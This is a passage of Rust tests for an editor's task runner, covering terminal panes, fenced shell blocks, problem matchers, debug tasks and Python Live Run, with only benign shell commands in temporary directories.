        .current_dir(tmp.path())
        .stdin(std::process::Stdio::piped())
        .stdout(std::process::Stdio::piped())
        .stderr(std::process::Stdio::piped())
        .spawn()
    {
        zsh.stdin
            .take()
            .unwrap()
            .write_all(typed.as_bytes())
            .unwrap();
        let out = zsh.wait_with_output().unwrap();
        assert_eq!(
            String::from_utf8_lossy(&out.stdout),
            "done\nexit=0\nexit=0\n#a b#c\nexit=0\n",
            "{}",
            String::from_utf8_lossy(&out.stderr)
        );
    }

    // Fish `source (... | psub)` shape and execution (#920).
    let code = "cd /\nread x; echo got $x\necho 'hi!'\t'back\\slash'\n";
    let cmd = super::fence_command("sh", code, &scripts, "/usr/bin/fish");
    assert!(cmd.starts_with("source (printf '%b' '"), "{cmd:?}");
    assert!(cmd.ends_with("' | psub)\r"), "{cmd:?}");
    assert!(!cmd.contains("$("), "{cmd:?}");
    if let Ok(mut fish) = std::process::Command::new("fish")
        .arg("-c")
        .arg(format!("{}; pwd", cmd.trim_end_matches('\r')))
        .env("XDG_CONFIG_HOME", tmp.path())
        .current_dir(tmp.path())
        .stdin(std::process::Stdio::piped())
        .stdout(std::process::Stdio::piped())
        .spawn()
    {
        fish.stdin.take().unwrap().write_all(b"typed\n").unwrap();
        let out = fish.wait_with_output().unwrap();
        assert_eq!(
            String::from_utf8_lossy(&out.stdout),
            "got typed\nhi! back\\slash\n/\n"
        );
    }
}

/// #920: a block of several lines settles its capture on the WHOLE block.
/// The pane reads typed lines as an interactive shell does, one command per
/// line between OSC 133 marks. Typed line by line, the block finished three
/// times, and its box and `{persist}` fence held only the first command's
/// output and exit.
#[test]
fn a_multi_line_blocks_capture_holds_every_line_and_the_blocks_exit() {
    let tmp = tempfile::tempdir().unwrap();
    let doc = tmp.path().join("BUILD.md");
    let code = "echo step-1\nprintf 'a\\nb\\nc\\n' | sort -r\n(exit 3)\n";
    std::fs::write(&doc, format!("```sh {{persist}}\n{code}```\n")).unwrap();
    let mut app = App::new(tmp.path().to_path_buf()).unwrap();
    let shell = "while :; do printf '\\033]133;A\\007$ \\033]133;B\\007'; \
                 IFS= read -r line || exit; printf '\\033]133;C\\007'; \
                 eval \"$line\"; printf '\\033]133;D;%d\\007' $?; done";
    let mut pane = crate::widgets::terminal::PtyTerminal::new_running(
        "/bin/sh",
        &[String::from("-c"), shell.into()],
        tmp.path(),
    )
    .unwrap();
    pane.set_manual_name(Some(String::from("BUILD.md:1")));
    app.insert_terminal(pane);
    let idx = app.terminals.len() - 1;
    crate::test_budget::await_spawned(
        crate::test_budget::tests::SHELL_PAINT_BASE,
        "the pane's first prompt",
        || !app.terminals[idx].prompt_lines().is_empty(),
    );
    let panes = app.terminals.len();
    app.run_block_in_pane(PendingRunBlock {
        pane_name: String::from("BUILD.md:1"),
        cwd: tmp.path().to_path_buf(),
        command: super::fence_command("sh", code, &tmp.path().join("blocks"), "/bin/sh"),
        code: code.to_string(),
        destructive: false,
        doc: Some(doc.clone()),
        block_line: 0,
        persist: true,
        capture_timeout: None,
    });
    assert_eq!(app.terminals.len(), panes, "the idle pane ran the block");
    let key = (String::from("BUILD.md:1"), 0);
    crate::test_budget::await_spawned(
        crate::test_budget::tests::SHELL_PAINT_BASE,
        "the block's capture to settle",
        || {
            app.settle_block_captures();
            app.block_outputs.contains_key(&key)
        },
    );
    let out = &app.block_outputs[&key];
    assert_eq!(out.text, "step-1\nc\nb\na", "every line's output");
    assert_eq!(out.exit, Some(3), "the exit the block ended with");
    let written = std::fs::read_to_string(&doc).unwrap();
    assert!(written.contains("step-1\nc\nb\na\n"), "{written}");
}

/// #1240, #1522: task problem matchers exclude hints from PROBLEMS, combine
/// matcher lists (`["$gcc", "$eslint-stylish"]`), exclusively own their pane
/// when assigned, skip one post-watch rescan, and fall back to built-in scans
/// when cleared.
#[test]
fn task_problem_matchers_filter_hints_combine_lists_and_yield_to_watch() {
    use crate::lsp::manager::DiagnosticSeverity;
    use crate::widgets::problems::ProblemItem;
    let tmp = tempfile::tempdir().unwrap();
    let mut app = App::new(tmp.path().to_path_buf()).unwrap();

    // Hints stay out of the PROBLEMS list and count (#1522).
    let a = tmp.path().join("a.rs");
    let row = |line: u32, severity: DiagnosticSeverity| ProblemItem {
        line,
        col: 0,
        col_utf16: false,
        severity,
        message: String::from("m"),
        source: String::from("task"),
        code: None,
        related: Vec::new(),
    };
    app.build_diagnostics.insert(
        a.clone(),
        vec![
            (1, row(0, DiagnosticSeverity::Hint)),
            (1, row(1, DiagnosticSeverity::Warning)),
        ],
    );
    app.build_diagnostics.insert(
        tmp.path().join("only_hints.rs"),
        vec![(1, row(0, DiagnosticSeverity::Hint))],
    );
    app.rebuild_problems();
    assert_eq!(app.problems.total_count(), 1, "only the warning counts");
    let listed: Vec<(&std::path::PathBuf, DiagnosticSeverity)> = app
        .problems
        .groups()
        .iter()
        .flat_map(|g| g.items.iter().map(move |i| (&g.path, i.severity)))
        .collect();
    assert_eq!(listed, vec![(&a, DiagnosticSeverity::Warning)]);
    app.build_diagnostics.clear();
    app.rebuild_problems();

    // Matcher lists report every listed matcher's problems (#1240).
    let matcher =
        crate::problem_matchers::from_tasks_json(&serde_json::json!(["$gcc", "$eslint-stylish"]))
            .map(std::sync::Arc::new);
    app.assign_task_matcher(9, matcher);
    let list_out = "bad.c:3:10: error: 'y' undeclared\n\nweb/app.js\n  1:5  error  a is unused  no-unused-vars\n";
    assert!(app.apply_build_scan(9, Some(tmp.path()), "gcc -c bad.c; ./lint.sh", list_out));
    let mut files: Vec<String> = app
        .problems
        .groups()
        .iter()
        .map(|g| g.path.file_name().unwrap().to_string_lossy().into_owned())
        .collect();
    files.sort();
    assert_eq!(files, ["app.js", "bad.c"]);
    app.build_diagnostics.clear();
    app.rebuild_problems();

    // An assigned pane matcher is exclusive, yields to a watch publish for one
    // rescan, and restores built-in scanning once cleared.
    let cwd = tmp.path().join("proj");
    std::fs::create_dir(&cwd).unwrap();
    let gcc = std::sync::Arc::new(crate::problem_matchers::well_known("$gcc").unwrap());
    app.assign_task_matcher(7, Some(gcc));
    let out = "main.c:7:3: error: expected ';'\nsrc/app.ts(4,10): error TS2322: nope\n";
    assert!(app.apply_build_scan(7, Some(&cwd), "make", out));
    let groups = app.problems.groups().to_vec();
    assert_eq!(groups.len(), 1, "{groups:?}");
    assert!(groups[0].path.ends_with("main.c"));

    assert!(app.install_build_diags(
        7,
        Some(&cwd),
        Vec::new(),
        crate::build_matchers::DEFAULT_TABSTOP
    ));
    assert!(app.problems.groups().is_empty(), "empty batch clears");
    app.watch_published_panes.insert(7);
    assert!(
        !app.apply_build_scan(7, Some(&cwd), "tsc --watch", out),
        "the post-watch rescan is skipped"
    );
    assert!(app.apply_build_scan(7, Some(&cwd), "make", "main.c:1:1: error: x\n"));
    assert_eq!(app.problems.groups().len(), 1);

    app.assign_task_matcher(7, None);
    assert!(app.apply_build_scan(7, Some(&cwd), "make", out));
    assert_eq!(
        app.problems.groups().len(),
        2,
        "without the task matcher both formats report"
    );
}

/// Resident seating never replays a persisted task: a stale record carrying
/// a task must not re-execute an instruction against the buffer on every
/// launch (and an @file task would freeze the UI thread on seat).
#[test]
fn resident_seating_never_replays_a_persisted_task() {
    let tmp = tempfile::tempdir().unwrap();
    let socket = tmp.path().join("collab.sock");
    let seen_task = std::rc::Rc::new(std::cell::RefCell::new(Some(String::from("sentinel"))));
    let mut app = App::new(tmp.path().to_path_buf()).unwrap();
    app.pair.record_path = tmp.path().join("x.pair.json");
    app.pair.socket = socket.clone();
    app.pair.host_lock_path = tmp.path().join("x.pair-host.lock");
    app.collab.config = Some((socket, crate::collab::CollabRole::Owner));
    let seen2 = seen_task.clone();
    app.pair.spawn_override = Some(Box::new(move |cfg| {
        *seen2.borrow_mut() = cfg.task.clone();
        anyhow::bail!("stop before a real child");
    }));
    crate::session::write_pair_record(
        &app.pair.record_path,
        &crate::session::PairRecord {
            model: None,
            name: "nav".into(),
            enabled: true,
            task: Some("delete the deprecated helpers".into()),
            provider: None,
            base_url: None,
            context: None,
            tuning: Default::default(),
        },
    )
    .unwrap();
    app.pair.last_check = None;
    app.maybe_seat_navigator();
    assert_eq!(
        *seen_task.borrow(),
        None,
        "the seat must never carry a persisted task"
    );
}

/// #430: a task must not be typed into a pane whose shell has walked away
/// from the task's directory.
///
/// Both defects lived in `run_project_task`'s copy of a guard that #392
/// fixed only on the runnable-fence side: `starts_with` accepted any
/// DESCENDANT, so a shell that had `cd`'d into a subdirectory was reused
/// and the task ran there. The two callers now share `pane_is_idle_at`,
/// so a correction cannot land on one and miss the other.
#[test]
fn a_task_pane_whose_shell_left_the_directory_is_not_reused() {
    let tmp = tempfile::tempdir().unwrap();
    // Only the build's own shell works out the sum, so the pane shows
    // `built_42` once the build has run and never before: the typed
    // `make build` line cannot contain it.
    std::fs::write(
        tmp.path().join("Makefile"),
        "build:\n\t@echo built_$$((40 + 2))\n",
    )
    .unwrap();
    std::fs::create_dir_all(tmp.path().join("sub")).unwrap();
    let mut app = App::new(tmp.path().to_path_buf()).unwrap();
    let chord = key(
        KeyCode::Char('B'),
        KeyModifiers::SUPER | KeyModifiers::SHIFT,
    );
    app.handle_key(chord).unwrap();

    // Wait for the build to finish and the pane's shell to come back to its
    // prompt in the task's folder, as the reuse path requires an idle pane.
    // The shell alone is not enough: a fresh pane's shell owns the
    // foreground before it has even started the build, so under load the
    // wait could pass at once and the check below meet `make` running
    // (#2650; #2167 fixed the same race in the rerun test).
    let root = tmp.path().canonicalize().unwrap();
    crate::test_budget::await_spawned(
        std::time::Duration::from_secs(10),
        "the build to run and the task pane's shell to return to its prompt",
        || {
            let t = &app.terminals[app.active_terminal];
            t.visible_text().contains("built_42")
                && t.foreground_is_shell()
                && t.kernel_shell_cwd() == Some(root.clone())
        },
    );
    let idx = app.active_terminal;
    let label = app.terminals[idx].label().to_string();
    // The control: standing in the task's own directory, the pane IS this
    // task's pane.
    assert!(
        pane_is_idle_at(&app.terminals[idx], &label, &root),
        "precondition: an idle pane at the task's own directory is reusable"
    );

    // Now walk the shell into a subdirectory, as a user reading a log or
    // poking at a subcrate would.
    app.terminals[idx].write_input(b"cd sub\r");
    let sub = root.join("sub");
    crate::test_budget::await_spawned(
        std::time::Duration::from_secs(10),
        "the shell to enter the subdirectory",
        || app.terminals[idx].kernel_shell_cwd() == Some(sub.clone()),
    );

    assert!(
        !pane_is_idle_at(&app.terminals[idx], &label, &root),
        "a shell that has left the task's directory is not the task's pane: \
         `starts_with` accepted any descendant and ran the task in `sub`"
    );

    // And the whole path agrees: rerunning opens a fresh pane at the right
    // directory rather than typing into the one that walked away.
    let before = app.terminals.len();
    app.handle_key(chord).unwrap();
    assert_eq!(
        app.terminals.len(),
        before + 1,
        "the task gets a pane standing where it will actually run"
    );
}

/// #250, #867: missing `preLaunchTask` and stale debug config selections error
/// cleanly; `postDebugTask` runs once on user stop or natural session exit,
/// stays idle when no session ran, and preserves missing-task notices over the
/// end message.
#[test]
fn debug_pre_and_post_launch_tasks_and_stale_selection() {
    // Missing preLaunchTask and stale debug config selection.
    let tmp = tempfile::tempdir().unwrap();
    std::fs::create_dir_all(tmp.path().join(".croft")).unwrap();
    std::fs::write(
        tmp.path().join(".croft/launch.json"),
        r#"[ { "name": "Built", "type": "lldb", "program": "/nope/bin", "preLaunchTask": "make everything" } ]"#,
    )
    .unwrap();
    let mut app = App::new(tmp.path().to_path_buf()).unwrap();
    app.open_debug_config_picker();
    app.list_picker.as_mut().unwrap().selected = 1;
    app.confirm_list_picker();
    assert!(
        app.status
            .contains("preLaunchTask \"make everything\" not found"),
        "{}",
        app.status
    );
    assert!(app.pending_debug_launch.is_none());
    app.selected_debug_config = Some(String::from("Deleted"));
    app.start_selected_debug();
    assert_eq!(app.selected_debug_config, None, "stale selection cleared");

    // Stopping with no running session does not trigger postDebugTask.
    let (_tmp, mut app) = app_with_cleanup_task();
    app.debug.post_tasks = vec![(app.active_workspace_root(), String::from("cleanup"))];
    app.debug_stop_by_user();
    assert_eq!(last_task_label(&app), None);

    // User stop runs postDebugTask once and drains the list.
    app.debug.sessions.push("A", stub_member(false));
    app.debug.post_tasks = vec![(app.active_workspace_root(), String::from("cleanup"))];
    app.debug_stop_by_user();
    assert_eq!(last_task_label(&app).as_deref(), Some("cleanup"));
    assert!(app.debug.post_tasks.is_empty(), "it runs once, not again");

    // Natural session termination runs postDebugTask too.
    let (_tmp, mut app) = app_with_cleanup_task();
    app.debug.sessions.push("A", stub_member(true));
    app.debug.post_tasks = vec![(app.active_workspace_root(), String::from("cleanup"))];
    poll_until_shrinks(&mut app, 1);
    assert!(app.debug.sessions.is_empty());
    assert_eq!(last_task_label(&app).as_deref(), Some("cleanup"));

    // Missing postDebugTask message outlives the session-ended status (#867).
    let tmp = tempfile::tempdir().unwrap();
    let mut app = App::new(tmp.path().to_path_buf()).unwrap();
    app.debug.sessions.push("out.py", stub_member(true));
    app.debug.post_tasks = vec![(app.active_workspace_root(), String::from("missing"))];
    poll_until_shrinks(&mut app, 1);
    assert!(app.debug.sessions.is_empty());
    assert!(
        app.status
            .starts_with("postDebugTask \"missing\" not found"),
        "{}",
        app.status
    );
}

// ---- Live Run (Cmd+K V) ----

/// The whole loop against a real interpreter, when the machine has one:
/// arm, tick until the run lands, and find its values on the tab.
#[test]
fn live_run_lands_a_real_run_on_the_tab() {
    let has_python = std::process::Command::new("python3")
        .arg("--version")
        .output()
        .is_ok_and(|o| o.status.success());
    if !has_python {
        return;
    }
    let tmp = tempfile::tempdir().unwrap();
    let mut app = app_with_open_file(tmp.path(), "a.py", "n = len('abc')\nprint(n * 2)\n");
    app.run_command(crate::widgets::command_palette::Command::ToggleLiveRun);
    let deadline = std::time::Instant::now() + std::time::Duration::from_secs(20);
    while app.editor.live_run.is_none() && std::time::Instant::now() < deadline {
        app.tick_live_run();
        std::thread::sleep(std::time::Duration::from_millis(20));
    }
    let view = app.editor.live_run.as_ref().expect("the run landed");
    assert_eq!(
        view.note(0, "n = len('abc')").map(|n| n[0].0.as_str()),
        Some("n = 3")
    );
    assert_eq!(
        view.note(1, "print(n * 2)").map(|n| n[0].0.as_str()),
        Some("\u{25b8} 6")
    );
    assert!(app.status.starts_with("Live Run: ok"), "{}", app.status);
}

/// Tick Live Run until `done`, within a load-scaled five seconds.
fn tick_live_run_until(app: &mut App, what: &str, mut done: impl FnMut(&App) -> bool) {
    crate::test_budget::await_spawned(std::time::Duration::from_secs(5), what, || {
        app.tick_live_run();
        done(app)
    });
}

/// #2597, #2600: Live Run refuses non-Python files, arms/disarms only the
/// active Python file (clearing trailers), automatically restarts after one
/// runner crash, stops once after two rapid crashes until re-armed, and
/// recovers when re-armed after an unseen second crash.
#[test]
fn live_run_toggling_and_runner_crash_recovery() {
    use crate::widgets::command_palette::Command;
    let tmp = tempfile::tempdir().unwrap();

    // Non-Python files are refused.
    let mut app = app_with_open_file(tmp.path(), "notes.txt", "hello\n");
    app.run_command(Command::ToggleLiveRun);
    assert!(app.live_run_files.is_empty());
    assert!(app.status.contains("Python"), "{}", app.status);

    // Arming and disarming a Python file clears its trailers.
    let mut app = app_with_open_file(tmp.path(), "a.py", "x = 1\n");
    let path = app.editor.path.clone().unwrap();
    app.run_command(Command::ToggleLiveRun);
    assert_eq!(app.live_run_files.iter().collect::<Vec<_>>(), vec![&path]);
    app.editor.live_run = Some(crate::live_run::View::default());
    app.run_command(Command::ToggleLiveRun);
    assert!(app.live_run_files.is_empty() && app.editor.live_run.is_none());

    // Single crash restarts and lands the run.
    let mut app = app_with_open_file(tmp.path(), "a.py", "x = 1\n");
    app.live_run_runner = Some(crate::live_run::Runner::crashing(1));
    app.run_command(Command::ToggleLiveRun);
    tick_live_run_until(&mut app, "the run after the crash", |app| {
        app.editor.live_run.is_some()
    });
    assert_eq!(app.status, "Live Run: ok (stand-in)");

    // Two rapid crashes stop the runner once until re-armed.
    let mut app = app_with_open_file(tmp.path(), "a.py", "x = 1\n");
    app.live_run_runner = Some(crate::live_run::Runner::crashing(2));
    app.run_command(Command::ToggleLiveRun);
    tick_live_run_until(&mut app, "the runner to stop", |app| {
        app.status == LIVE_RUN_STOPPED
    });
    assert!(app.editor.live_run.is_none());
    app.status.clear();
    app.tick_live_run();
    assert_eq!(app.status, "", "it says so once");
    app.run_command(Command::ToggleLiveRun);
    app.run_command(Command::ToggleLiveRun);
    tick_live_run_until(&mut app, "the run after turning it on", |app| {
        app.editor.live_run.is_some()
    });

    // Unseen second crash recovers when Live Run is turned back on (#2600).
    let mut app = app_with_open_file(tmp.path(), "a.py", "x = 1\n");
    app.live_run_runner = Some(crate::live_run::Runner::crashing(2));
    let thread_ends = |app: &mut App| {
        crate::test_budget::await_spawned(
            std::time::Duration::from_secs(5),
            "the runner's thread to end",
            || app.live_run_runner.as_mut().unwrap().has_ended(),
        );
    };
    app.run_command(Command::ToggleLiveRun);
    app.tick_live_run();
    thread_ends(&mut app);
    app.tick_live_run();
    thread_ends(&mut app);
    app.run_command(Command::ToggleLiveRun);
    app.run_command(Command::ToggleLiveRun);
    tick_live_run_until(&mut app, "the run after turning it on", |app| {
        app.editor.live_run.is_some()
    });
    assert_ne!(app.status, LIVE_RUN_STOPPED);
}

/// #856: finished tasks and fenced blocks replace their own `"Running …"`
/// status with exit code and elapsed time, leave newer or other tasks' statuses
/// intact, and fall back to the long-command notice when a newer status won.
#[test]
fn finished_task_and_block_status_rules_and_guards() {
    let tmp = tempfile::tempdir().unwrap();
    let mut app = App::new(tmp.path().to_path_buf()).unwrap();

    // Success and failure outcomes for tasks.
    let pane = app.run_project_task(long_task("make report")).unwrap();
    assert_eq!(app.status, "Running make report");
    finish_pane_command(&mut app, pane, Some(0), 300);
    assert_eq!(app.status, "make report finished (exit 0, 0.3 s)");

    let pane = app.run_project_task(long_task("make check")).unwrap();
    assert_eq!(app.status, "Running make check");
    finish_pane_command(&mut app, pane, Some(2), 1500);
    assert_eq!(app.status, "make check failed (exit 2, 1.5 s)");

    // Runnable fenced block outcome.
    app.run_block_in_pane(PendingRunBlock {
        pane_name: String::from("README.md:1"),
        cwd: tmp.path().to_path_buf(),
        command: String::from("sleep 600\r"),
        code: String::from("sleep 600\n"),
        destructive: false,
        doc: None,
        block_line: 0,
        persist: false,
        capture_timeout: None,
    });
    assert_eq!(app.status, "Running README.md:1");
    let block_pane = app
        .terminals
        .iter()
        .find(|t| t.label() == "README.md:1")
        .expect("the block's pane")
        .uid();
    finish_pane_command(&mut app, block_pane, Some(1), 300);
    assert_eq!(app.status, "README.md:1 failed (exit 1, 0.3 s)");

    // Newer status in the bar is not overwritten by a short task finishing.
    let pane = app.run_project_task(long_task("make report")).unwrap();
    app.status = String::from("Saved Makefile");
    finish_pane_command(&mut app, pane, Some(0), 300);
    assert_eq!(app.status, "Saved Makefile");

    // Concurrent tasks settle only their own `"Running …"` status.
    let b = app.run_project_task(long_task("b")).unwrap();
    let a = app.run_project_task(long_task("a")).unwrap();
    assert_ne!(a, b, "two tasks, two panes");
    assert_eq!(app.status, "Running a");
    finish_pane_command(&mut app, b, Some(0), 300);
    assert_eq!(app.status, "Running a", "b's end is not a's");
    finish_pane_command(&mut app, a, Some(0), 300);
    assert_eq!(app.status, "a finished (exit 0, 0.3 s)");

    // Unfocused long task reports its outcome, or falls back to long-command notice.
    let pane = app.run_project_task(long_task("make report")).unwrap();
    app.focus_pane(Pane::Editor);
    finish_pane_command(&mut app, pane, Some(0), 12_000);
    assert_eq!(app.status, "make report finished (exit 0, 12.0 s)");

    let pane = app.run_project_task(long_task("make check")).unwrap();
    app.focus_pane(Pane::Editor);
    app.status = String::from("Saved Makefile");
    finish_pane_command(&mut app, pane, Some(0), 12_000);
    assert_eq!(
        app.status,
        "Command in Task: make check finished: exit 0 in 12.0s"
    );
}

/// #912 (comment): a task typed into a shell that it then ends (`echo
/// boom; exit 3`) kept "Running fail" for good: a shell that exits sends
/// no command-finished mark. Its exit code is now the task's outcome, and
/// the pane stays so the output can be read.
#[test]
fn a_task_that_exits_its_shell_reports_the_exit_code() {
    let tmp = tempfile::tempdir().unwrap();
    let mut app = App::new(tmp.path().to_path_buf()).unwrap();
    let mut task = long_task("fail");
    task.command = String::from("echo out_$((40 + 2)); exit 3");
    let pane = app.run_project_task(task).unwrap();
    assert_eq!(app.status, "Running fail");
    crate::test_budget::await_spawned(
        std::time::Duration::from_millis(1500),
        "the task's shell to exit",
        || {
            app.drain_terminal_bells();
            app.status != "Running fail"
        },
    );
    assert!(
        app.status.starts_with("fail failed (exit 3, "),
        "{}",
        app.status
    );
    let t = app
        .terminals
        .iter()
        .find(|t| t.uid() == pane)
        .expect("the task's pane stays");
    assert!(t.has_exited());
    assert!(t.visible_text().contains("out_42"), "the output stays");
}

/// Whole-project TypeScript check reports an empty `tsconfig.json` without
/// invoking `tsc`, while plain configs (including `"files": []` paired with
/// `include` or `extends`) still run one `tsc --noEmit`.
#[cfg(unix)]
#[test]
fn tsconfig_project_check_handles_empty_and_plain_configs() {
    let tmp = fake_tsc_workspace(r#"{ "files": [] }"#);
    let (status, calls) = run_project_check(&tmp);
    assert_eq!(
        status,
        "Whole-project check: tsconfig.json includes no files"
    );
    assert_eq!(calls, "", "nothing is run");

    for tsconfig in [
        r#"{ "compilerOptions": { "strict": true } }"#,
        r#"{ "files": [], "include": ["src"] }"#,
        r#"{ "extends": "./tsconfig.base.json", "files": [] }"#,
    ] {
        let tmp = fake_tsc_workspace(tsconfig);
        let (status, calls) = run_project_check(&tmp);
        assert_eq!(calls, "--noEmit\n", "{tsconfig}");
        assert_eq!(status, "Whole-project check: no problems", "{tsconfig}");
    }
}

/// #1065: a task matcher whose `fileLocation` reads the disk (a `search`
/// walks folders) never resolves on the UI loop: the scan returns at once
/// with nothing installed, and the worker's result lands on a later drain.
/// An install for the pane in the meantime retires it, so a result that
/// comes back late never replaces fresher problems.
#[test]
fn a_search_file_location_resolves_off_the_ui_loop_and_a_late_result_is_dropped() {
    let tmp = tempfile::tempdir().unwrap();
    std::fs::create_dir_all(tmp.path().join("packages/ui/src")).unwrap();
    std::fs::write(tmp.path().join("packages/ui/src/main.c"), "int x;\n").unwrap();
    let mut app = App::new(tmp.path().to_path_buf()).unwrap();
    let search = crate::problem_matchers::from_tasks_json_in(
        &serde_json::json!({ "base": "$gcc", "fileLocation": "search" }),
        tmp.path(),
    )
    .map(std::sync::Arc::new);
    app.assign_task_matcher(4, search);

    let out = "src/main.c:1:5: error: boom\n";
    assert!(
        !app.apply_build_scan(4, Some(tmp.path()), "make", out),
        "nothing is installed before the paths resolve"
    );
    assert!(app.problems.groups().is_empty());
    wait_for_worker(&mut app);
    assert!(app.drain_resolved_problems());
    let groups = app.problems.groups().to_vec();
    assert_eq!(groups.len(), 1, "{groups:?}");
    assert_eq!(
        groups[0].path,
        tmp.path().join("packages/ui/src/main.c"),
        "found by the search"
    );

    // A second batch goes to the worker, then the pane installs a newer
    // one before it is back: the late result must not replace it.
    assert!(!app.apply_build_scan(4, Some(tmp.path()), "make", out));
    assert!(app.install_build_diags(
        4,
        Some(tmp.path()),
        Vec::new(),
        crate::build_matchers::DEFAULT_TABSTOP
    ));
    assert!(app.problems.groups().is_empty(), "the newer, empty batch");
    wait_for_worker(&mut app);
    assert!(
        !app.drain_resolved_problems(),
        "a retired batch is never installed"
    );
    assert!(app.problems.groups().is_empty());
}

/// Waits for the problem-paths worker's result (#1065), then hands it back
/// for [`App::drain_resolved_problems`].
fn wait_for_worker(app: &mut App) {
    let resolved = app
        .problem_paths
        .1
        .recv_timeout(std::time::Duration::from_secs(10))
        .expect("the worker resolves the batch");
    app.problem_paths.0.send(resolved).unwrap();
}

/// #1065: a `relative` location based on `src` names `../main.c` as
/// `src/../main.c`. Worked out on the disk, on the worker, it is the
/// `main.c` an open editor holds, so the Open Files scope shows its problem
/// instead of hiding it behind a path no editor has.
#[test]
fn a_relative_parent_step_shows_under_the_open_files_scope() {
    let tmp = tempfile::tempdir().unwrap();
    let ws = tmp.path();
    std::fs::create_dir_all(ws.join("src")).unwrap();
    std::fs::write(ws.join("main.c"), "int x;\n").unwrap();
    let mut app = App::new(ws.to_path_buf()).unwrap();
    app.editor.open_pinned(&ws.join("main.c")).unwrap();
    app.problems.scope = crate::widgets::problems::ProblemScope::OpenFiles;
    let relative = crate::problem_matchers::from_tasks_json_in(
        &serde_json::json!({
            "base": "$gcc",
            "fileLocation": ["relative", "${workspaceFolder}/src"]
        }),
        ws,
    )
    .map(std::sync::Arc::new);
    app.assign_task_matcher(4, relative);

    assert!(
        !app.apply_build_scan(4, Some(ws), "make", "../main.c:1:5: error: boom\n"),
        "a `..` resolves on the worker, not the UI loop"
    );
    wait_for_worker(&mut app);
    assert!(app.drain_resolved_problems());
    let groups = app.problems.groups().to_vec();
    assert_eq!(groups.len(), 1, "{groups:?}");
    assert_eq!(groups[0].path, ws.join("main.c"));
}

/// #1373: Rerun Last Task runs the task in the folder it ran in, on that
/// folder's interpreter, also with a file of another folder focused.
#[cfg(unix)]
#[test]
fn a_rerun_stays_in_the_folder_the_task_ran_in() {
    let tmp = tempfile::tempdir().unwrap();
    let base = tmp.path().canonicalize().unwrap();
    let (a, b) = (base.join("a"), base.join("b"));
    for dir in [&a, &b] {
        std::fs::create_dir(dir).unwrap();
        std::fs::write(
            dir.join("pyproject.toml"),
            "[project]\nname = \"x\"\n\n[project.scripts]\nserve = \"x:main\"\n",
        )
        .unwrap();
        std::fs::write(dir.join("main.py"), "").unwrap();
    }
    let mut app = App::new(a.clone()).unwrap();
    app.add_workspace_folder(b.clone());
    app.settle_workspace_load();
    for dir in [&a, &b] {
        let python = dir.join("env/bin/python");
        std::fs::create_dir_all(python.parent().unwrap()).unwrap();
        std::os::unix::fs::symlink("/bin/sh", &python).unwrap();
        crate::python_env::set_workspace_explicit(dir, Some(python));
    }
    app.editor.open_pinned(&a.join("main.py")).unwrap();
    let task = crate::tasks::discover_tasks(&a).remove(0);
    app.run_project_task(task);
    app.editor.open_pinned(&b.join("main.py")).unwrap();
    assert_eq!(app.active_workspace_root(), b);
    app.rerun_last_task();
    assert_eq!(app.last_task_root, a);
    let ran = app.last_task.clone().unwrap().command;
    assert!(ran.starts_with(a.to_str().unwrap()), "{ran}");

    app.last_task_root = base.join("gone");
    app.rerun_last_task();
    assert!(
        app.status.contains("no longer in the workspace"),
        "{}",
        app.status
    );
    for dir in [&a, &b] {
        crate::python_env::clear_workspace(dir);
    }
}

/// #967: running a tasks.json task with `dependsOn` runs each dependency in its
/// own `Task: <label>` pane (honouring its `problemMatcher`), advances to the
/// dependent task on exit 0, and stops before the dependent task on non-zero exit.
#[test]
fn tasks_json_depends_on_runs_dependencies_first_populates_problems_and_stops_on_failure() {
    let tmp = tempfile::tempdir().unwrap();
    let vscode = tmp.path().join(".vscode");
    std::fs::create_dir(&vscode).unwrap();
    std::fs::write(
        vscode.join("tasks.json"),
        r#"{
          "version": "2.0.0",
          "tasks": [
            {
              "label": "lint",
              "type": "shell",
              "command": "echo lint",
              "problemMatcher": {
                "owner": "mylint",
                "fileLocation": ["relative", "${workspaceFolder}"],
                "pattern": {
                  "regexp": "^(.*):(\\d+):(\\d+) (E|W) (.*)$",
                  "file": 1, "line": 2, "column": 3, "severity": 4, "message": 5
                }
              }
            },
            {
              "label": "build",
              "type": "shell",
              "command": "echo building",
              "dependsOn": ["lint"],
              "group": { "kind": "build", "isDefault": true }
            }
          ]
        }"#,
    )
    .unwrap();

    // 1. Failing dependency populates PROBLEMS and stops `build` from running.
    let mut app = App::new(tmp.path().to_path_buf()).unwrap();
    let tasks = crate::tasks::discover_tasks(tmp.path());
    let build = tasks.iter().find(|t| t.label == "build").unwrap().clone();
    let lint_pane = app
        .run_project_task(build.clone())
        .expect("lint dependency pane starts first");
    assert!(
        app.terminals.iter().any(|t| t.label() == "Task: lint"),
        "dependency pane must open"
    );
    assert!(
        !app.terminals.iter().any(|t| t.label() == "Task: build"),
        "dependent task must wait for lint"
    );
    // A matching string in untrusted terminal output cannot release the gate.
    app.terminals
        .iter()
        .find(|t| t.uid() == lint_pane)
        .unwrap()
        .finish_command_with_output_for_test(
            "echo lint",
            "",
            Some(0),
            std::time::Duration::ZERO,
            false,
        );
    app.drain_terminal_bells();
    assert!(!app.terminals.iter().any(|t| t.label() == "Task: build"));
    assert_eq!(app.pending_task_chains.len(), 1);
    app.terminals
        .iter()
        .find(|t| t.uid() == lint_pane)
        .unwrap()
        .finish_command_with_output_for_test(
            "echo lint",
            "src/a.py:4:2 E bad token\n",
            Some(1),
            std::time::Duration::from_millis(50),
            true,
        );
    app.drain_terminal_bells();
    assert_eq!(
        app.problems.total_count(),
        1,
        "lint's problemMatcher must populate PROBLEMS"
    );
    assert!(
        !app.terminals.iter().any(|t| t.label() == "Task: build"),
        "build must NOT start after lint exited 1"
    );
    assert!(
        app.status.contains("stopped") && app.status.contains("lint"),
        "status must report the failing dependency: {}",
        app.status
    );

    // 2. Passing dependency starts `Task: build` next.
    let lint_pane2 = app.run_project_task(build).expect("lint starts again");
    app.terminals
        .iter()
        .find(|t| t.uid() == lint_pane2)
        .unwrap()
        .finish_command_with_output_for_test(
            "echo lint",
            "ok\n",
            Some(0),
            std::time::Duration::from_millis(50),
            true,
        );
    app.drain_terminal_bells();
    assert!(
        app.terminals.iter().any(|t| t.label() == "Task: build"),
        "build must start once lint exits 0"
    );
    assert_eq!(app.status, "Running build");
}

/// #967: `dependsOrder: "parallel"` launches dependencies concurrently, a
/// `dependsOn`-only compound task finishes cleanly without spawning an empty
/// pane, and `${lineNumber}` / `${selectedText}` / `${relativeFile}` read from
/// the active editor.
#[test]
fn tasks_json_depends_on_parallel_and_compound_only_and_editor_variables() {
    let tmp = tempfile::tempdir().unwrap();
